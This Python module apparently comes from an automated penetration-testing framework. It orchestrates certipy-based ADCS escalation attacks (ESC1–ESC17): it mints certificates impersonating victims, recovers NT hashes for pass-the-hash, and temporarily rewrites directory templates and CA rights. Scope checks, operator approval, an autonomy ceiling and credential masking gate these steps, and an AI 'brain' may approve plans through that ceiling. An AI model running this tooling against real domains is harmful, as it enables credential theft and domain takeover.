"""ADCS exploitation as acting plans. Two tiers, both `certipy`, both single-reveal:

  * certipy_esc (mint tier): `certipy req` mints a certificate by abusing an ESC the `certipy find`
    enumeration reported (ESC1/2/3/6/9/10/13/15/17), then (by default) `certipy auth` recovers the
    victim's NT hash. ESC3 is the enrollment-agent two-cert chain. No directory writes. The intrusive
    counterpart to adcs_find, and the certipy twin of the relay's ESC8.
  * certipy_adwrite (AD-write tier, below): the ESCs that WRITE to the directory/CA first (ESC4/ESC7,
    ESC9/10/16 account-UPN swap), mint through the window, then auto-revert.

certipy auth also mints a Kerberos TGT, but we keep only the NT hash (the durable pass-the-hash loot);
the ccache is shredded with the workdir, never stored. Ticket reuse would need its own depot kind
with the same tmpfs/shred discipline -- a future slice, deliberately not here.

Registered from its own module like the other acting tools, so the engine is not edited. Everything
governance-shaped -- scope, the autonomy ceiling, the egress lock, the single reveal + mask-assert --
is `_run_acting`'s; only the per-tool parts are here.

HYGIENE (structural, enforced the same as every acting tool):
  * The enrollment login is revealed only in `_run_acting`, masked in the argv, never persisted.
  * The minted PFX (base64) and the recovered NT hash reach the depot ONLY inside `_esc_ingest`. The
    runner produced them in a tmpfs-preferring dir and SHREDDED the key material (PFX + ccache) there.
  * The raw_dir artifact and the IngestResult carry METADATA only -- who we impersonated, which
    template/CA, and whether a cert/hash resulted -- never the cert, the key, or the hash.
"""

from __future__ import annotations

import uuid
from datetime import datetime, timezone

from ..models import Plan, PlanStatus, StepState, Transport
from ..policy.scope import Verdict
from ..tools import certipy, nmap
from . import acting
from .acting import Acting, IngestResult


def _now() -> datetime:
    return datetime.now(timezone.utc)


def _esc_ingest(engine, plan, step, esc) -> IngestResult:
    """The only place the minted PFX and the recovered NT hash are handled. Both go to the depot
    (encrypted); the artifact + IngestResult get metadata only. `esc` is the runner's esc dict:
    {minted, authenticated, pfx_b64, pfx_name, nt_hash, lm_hash, upn}."""
    esc = esc or {}
    spec = step.acting
    dc = plan.targets[0] if plan.targets else spec.get("dc_ip", "")
    who = esc.get("upn") or spec.get("upn") or spec.get("subject") or spec.get("template", "")
    origin = f"adcs:{plan.id}"

    has_cert = bool(esc.get("pfx_b64"))
    if has_cert:
        engine.depot.add_manual(
            "certificate", esc["pfx_b64"], account=who, origin=origin, tool="certipy",
            note=f"certificate minted via ADCS relay-free enrollment (template {spec.get('template','')})",
        )
    has_hash = bool(esc.get("nt_hash"))
    if has_hash:
        engine.depot.add_manual(
            "hash", esc["nt_hash"], account=who, realm=spec.get("domain", ""),
            hash_type="nt", origin=origin, tool="certipy", found_on=dc,
        )

    # METADATA ONLY to the artifact: the cert, the key and the hash are in the depot and nowhere else.
    raw = engine.raw_dir / plan.id
    raw.mkdir(parents=True, exist_ok=True)
    (raw / f"{step.id}.txt").write_text(
        f"ADCS exploitation via {spec.get('ca','')} / {spec.get('template','')}\n"
        f"impersonated: {who or '(unknown)'}\n"
        f"minted certificate: {'yes (in depot)' if has_cert else 'NO'}\n"
        f"authenticated -> NT hash: {'yes (in depot)' if has_hash else 'no'}\n",
        encoding="utf-8",
    )
    body = {
        "minted": has_cert, "authenticated": bool(esc.get("authenticated")) and has_hash,
        "impersonated": who, "template": spec.get("template", ""), "ca": spec.get("ca", ""),
        "cert_stored": has_cert, "hash_stored": has_hash,
    }
    return IngestResult(evidence=dict(body), result=dict(body), coverage_ports="adcs_esc")


acting.register(Acting(
    kind="certipy_esc",
    tool="certipy",
    mode="adcs_esc",
    coverage_check="certipy_esc",
    reveal=True,
    needs_directory=False,
    spec_of=lambda step: certipy.CertipyReqSpec(**step.acting),
    build_request=lambda spec, **secret: spec.to_request(**secret),
    masked_command=lambda request: certipy.render_req_command(request),
    started_extra=lambda spec, request: {
        "argv": certipy.build_req_argv(request, mask=True),  # enrollment login masked
        "credential_id": spec.credential_id,
        "ca": spec.ca, "template": spec.template, "authenticate": spec.authenticate,
    },
    run=lambda runner, request: runner.run_certipy_esc(request),
    ingest=_esc_ingest,
))


def create_adcs_esc(
    engine,
    dc_ip: str,
    domain: str,
    username: str,
    credential_id: str,
    ca: str,
    template: str,
    *,
    upn: str | None = None,
    dns: str | None = None,
    sid: str | None = None,
    subject: str | None = None,
    application_policies: list[str] | None = None,
    key_size: int | None = None,
    agent_template: str | None = None,
    on_behalf_of: str | None = None,
    authenticate: bool = True,
    requested_by: str = "brain",
) -> Plan:
    """ADCS exploitation as a plan: with an enrollment login, mint a certificate off a vulnerable
    template/CA (ESC1/2/6/9/10/13/15/17 per the options given) and, by default, authenticate with it
    to recover the victim's NT hash. Setting agent_template + on_behalf_of runs the ESC3 enrollment-
    agent chain (mint an agent cert, then enroll on behalf of the victim). The DC/CA address is the
    policy target; intrusive, so scope, the autonomy ceiling and operator approval gate it. The login
    is revealed only at run time.

    A free function (not an engine method), to keep the intrusive tier off the engine file."""
    from .engine import PlaybookError

    if "adcs_exploit" not in engine.playbooks:
        raise PlaybookError("the adcs_exploit playbook is not available")
    try:
        spec = certipy.CertipyReqSpec(
            domain=domain, username=username, dc_ip=dc_ip, credential_id=credential_id,
            ca=ca, template=template, upn=upn, dns=dns, sid=sid, subject=subject,
            application_policies=list(application_policies or []), key_size=key_size,
            agent_template=agent_template, on_behalf_of=on_behalf_of,
            authenticate=authenticate,
        )
    except ValueError as exc:
        raise PlaybookError(str(exc)) from exc

    action_class = spec.action_class()
    scope = engine._scope()
    try:
        part = scope.partition(dc_ip, action_class)
    except ValueError as exc:
        raise PlaybookError(str(exc)) from exc
    allowed = part.networks(Verdict.allow) + part.networks(Verdict.ask)

    status, note = PlanStatus.pending_approval, ""
    if not allowed:
        status, note = PlanStatus.blocked, f"The scope policy does not allow ADCS enrollment against {dc_ip}."

    step = StepState(
        id="adcs_esc", title=f"ADCS exploit: req {template}{' + auth' if authenticate else ''}",
        tool="certipy", targets_from="plan.targets", acting=spec.model_dump(mode="json"),
    )
    if status is PlanStatus.pending_approval:
        step.command = engine.preview("certipy_esc", spec)
    plan = Plan(
        id=f"plan-{uuid.uuid4().hex[:8]}",
        playbook="adcs_exploit",
        title=f"ADCS exploit: {template} via {ca} ({domain})",
        kind="certipy_esc",
        action_class=action_class,
        transport=Transport.execute,
        profile=nmap.Profile.careful,
        requested_targets=[part.target],
        targets=[str(n) for n in allowed],
        scope=[part],
        status=status,
        steps=[step],
        note=note,
        requested_by=requested_by,
        created=_now(),
    )
    engine.store.plans[plan.id] = plan
    engine.store.save()
    engine.evidence.append(
        "plan_created",
        {
            "plan": plan.id, "playbook": "adcs_exploit", "kind": "certipy_esc",
            "requested": plan.requested_targets, "allowed": plan.targets,
            "domain": spec.domain, "username": spec.username, "credential_id": credential_id,
            "ca": spec.ca, "template": spec.template, "authenticate": spec.authenticate,
            "action_class": action_class.value, "status": status.value,
            "scope": [part.model_dump(mode="json")],
        },
        operator=requested_by,
    )
    if status is PlanStatus.pending_approval and requested_by == "brain" and engine.autonomy is not None:
        approver, plan.autonomy = engine.autonomy.decide(plan)
        engine.store.save()
        if approver:
            engine.approve(plan.id, approver)
            engine.autonomy.used(approver, plan)
    return plan


# ==================================================================================================
# ADCS AD-WRITE exploitation (ESC4/ESC7/ESC9/ESC10): modify the directory/CA, mint, then RESTORE --
# all in one runner job. The write + its exact inverse are paired, so the window is open only for the
# enrollment. Same single-reveal hygiene as the mint-only ESC above, plus a ChangeRecord (metadata +
# how to undo) and -- the crux -- a LOUD surfacing when the in-run auto-revert FAILED, so a directory
# left misconfigured is never read as a clean success.

def _adwrite_ingest(engine, plan, step, adw) -> IngestResult:
    """The only place the minted PFX and the recovered NT hash are handled (-> depot, encrypted). The
    artifact + IngestResult get METADATA only: variant, who, whether a cert/hash resulted, and the
    revert state. If the auto-revert FAILED, the open ChangeRecord + the masked manual revert command
    are surfaced on the plan note and the evidence -- the operator must close the window by hand."""
    adw = adw or {}
    spec = step.acting
    variant = adw.get("variant") or spec.get("variant", "")
    dc = plan.targets[0] if plan.targets else spec.get("dc_ip", "")
    who = adw.get("upn") or spec.get("victim_upn") or spec.get("upn") or spec.get("template", "")
    origin = f"adcs-adwrite:{plan.id}"

    has_cert = bool(adw.get("pfx_b64"))
    if has_cert:
        engine.depot.add_manual(
            "certificate", adw["pfx_b64"], account=who, origin=origin, tool="certipy",
            note=f"certificate minted via ADCS {variant} AD-write window (template {spec.get('template','')})",
        )
    has_hash = bool(adw.get("nt_hash"))
    if has_hash:
        engine.depot.add_manual(
            "hash", adw["nt_hash"], account=who, realm=spec.get("domain", ""),
            hash_type="nt", origin=origin, tool="certipy", found_on=dc,
        )

    change = adw.get("change") or {}
    reverted = bool(adw.get("reverted"))
    revert_failed = bool(adw.get("revert_failed"))
    manual = adw.get("manual_revert") or change.get("revert_hint") or ""

    # METADATA ONLY to the artifact. The cert, the key and the hash are in the depot and nowhere else.
    raw = engine.raw_dir / plan.id
    raw.mkdir(parents=True, exist_ok=True)
    (raw / f"{step.id}.txt").write_text(
        f"ADCS AD-write exploitation ({variant})\n"
        f"write: {change.get('kind','')} on {change.get('object','')} ({change.get('value','')})\n"
        f"setup applied: {'yes' if adw.get('setup_ok') else 'NO'}\n"
        f"minted certificate: {'yes (in depot)' if has_cert else 'no'}\n"
        f"authenticated -> NT hash: {'yes (in depot)' if has_hash else 'no'}\n"
        f"window reverted: {'yes' if reverted else 'NO -- STILL OPEN'}\n"
        + (f"MANUAL REVERT REQUIRED: {manual}\n" if revert_failed else ""),
        encoding="utf-8",
    )

    if revert_failed:
        warn = (f"WARNING: the ADCS {variant} AD-write was NOT reverted automatically -- the directory "
                f"is still modified ({change.get('kind','')} on {change.get('object','')}). Close it by "
                f"hand: {manual}")
        plan.note = (getattr(plan, "note", "") + " | " + warn).strip(" |")

    body = {
        "variant": variant, "setup_ok": bool(adw.get("setup_ok")),
        "minted": has_cert, "authenticated": bool(adw.get("authenticated")) and has_hash,
        "impersonated": who, "template": spec.get("template", ""), "ca": spec.get("ca", ""),
        "cert_stored": has_cert, "hash_stored": has_hash,
        "change_kind": change.get("kind", ""), "change_object": change.get("object", ""),
        "reverted": reverted, "revert_failed": revert_failed,
        "manual_revert": manual if revert_failed else "",  # masked command; safe to log, only when needed
    }
    return IngestResult(evidence=dict(body), result=dict(body), coverage_ports="adcs_adwrite")


acting.register(Acting(
    kind="certipy_adwrite",
    tool="certipy",
    mode="adcs_adwrite",
    coverage_check="certipy_adwrite",
    reveal=True,
    needs_directory=False,
    spec_of=lambda step: certipy.CertipyAdWriteSpec(**step.acting),
    build_request=lambda spec, **secret: spec.to_request(**secret),
    masked_command=lambda request: certipy.render_adwrite_command(request),
    started_extra=lambda spec, request: {
        "argv": certipy.build_adwrite_setup_argv(request, mask=True),  # the WRITE argv, login masked
        "credential_id": spec.credential_id,
        "variant": spec.variant.value, "ca": spec.ca, "template": spec.template,
        "esc7_right": spec.esc7_right.value if spec.esc7_right else None,
        "mints": request.mints(),
    },
    run=lambda runner, request: runner.run_certipy_adwrite(request),
    ingest=_adwrite_ingest,
))


def create_adcs_write(
    engine,
    variant: str,
    dc_ip: str,
    domain: str,
    username: str,
    credential_id: str,
    ca: str,
    *,
    template: str | None = None,
    upn: str | None = None,
    sid: str | None = None,
    application_policies: list[str] | None = None,
    esc1_target_sid: str | None = None,
    esc7_right: str | None = None,
    esc7_template: str | None = None,
    target_account: str | None = None,
    victim_upn: str | None = None,
    requested_by: str = "brain",
) -> Plan:
    """ADCS AD-write exploitation as a plan: with an enrollment login, WRITE to the directory/CA to
    open a window (ESC4 template overwrite, ESC7 CA control, ESC9/ESC10/ESC16 account-UPN swap), mint through
    it, then RESTORE -- all in one runner job. The DC/CA address is the policy target; intrusive, so
    scope, the autonomy ceiling and operator approval gate it. The login is revealed only at run time.

    A free function (not an engine method), to keep the intrusive tier off the engine file."""
    from .engine import PlaybookError

    if "adcs_adwrite" not in engine.playbooks:
        raise PlaybookError("the adcs_adwrite playbook is not available")
    try:
        spec = certipy.CertipyAdWriteSpec(
            variant=certipy.AdWriteVariant(variant), domain=domain, username=username, dc_ip=dc_ip,
            credential_id=credential_id, ca=ca, template=template, upn=upn, sid=sid,
            application_policies=list(application_policies or []), esc1_target_sid=esc1_target_sid,
            esc7_right=certipy.Esc7Right(esc7_right) if esc7_right else None, esc7_template=esc7_template,
            target_account=target_account, victim_upn=victim_upn,
        )
    except ValueError as exc:
        raise PlaybookError(str(exc)) from exc

    action_class = spec.action_class()
    scope = engine._scope()
    try:
        part = scope.partition(dc_ip, action_class)
    except ValueError as exc:
        raise PlaybookError(str(exc)) from exc
    allowed = part.networks(Verdict.allow) + part.networks(Verdict.ask)

    status, note = PlanStatus.pending_approval, ""
    if not allowed:
        status, note = PlanStatus.blocked, f"The scope policy does not allow ADCS AD-write against {dc_ip}."

    step = StepState(
        id="adcs_adwrite", title=f"ADCS AD-write: {spec.variant.value} on {ca}",
        tool="certipy", targets_from="plan.targets", acting=spec.model_dump(mode="json"),
    )
    if status is PlanStatus.pending_approval:
        step.command = engine.preview("certipy_adwrite", spec)
    plan = Plan(
        id=f"plan-{uuid.uuid4().hex[:8]}",
        playbook="adcs_adwrite",
        title=f"ADCS AD-write: {spec.variant.value} via {ca} ({domain})",
        kind="certipy_adwrite",
        action_class=action_class,
        transport=Transport.execute,
        profile=nmap.Profile.careful,
        requested_targets=[part.target],
        targets=[str(n) for n in allowed],
        scope=[part],
        status=status,
        steps=[step],
        note=note,
        requested_by=requested_by,
        created=_now(),
    )
    engine.store.plans[plan.id] = plan
    engine.store.save()
    engine.evidence.append(
        "plan_created",
        {
            "plan": plan.id, "playbook": "adcs_adwrite", "kind": "certipy_adwrite",
            "requested": plan.requested_targets, "allowed": plan.targets,
            "domain": spec.domain, "username": spec.username, "credential_id": credential_id,
            "variant": spec.variant.value, "ca": spec.ca, "template": spec.template,
            "esc7_right": spec.esc7_right.value if spec.esc7_right else None,
            "action_class": action_class.value, "status": status.value,
            "scope": [part.model_dump(mode="json")],
        },
        operator=requested_by,
    )
    if status is PlanStatus.pending_approval and requested_by == "brain" and engine.autonomy is not None:
        approver, plan.autonomy = engine.autonomy.decide(plan)
        engine.store.save()
        if approver:
            engine.approve(plan.id, approver)
            engine.autonomy.used(approver, plan)
    return plan
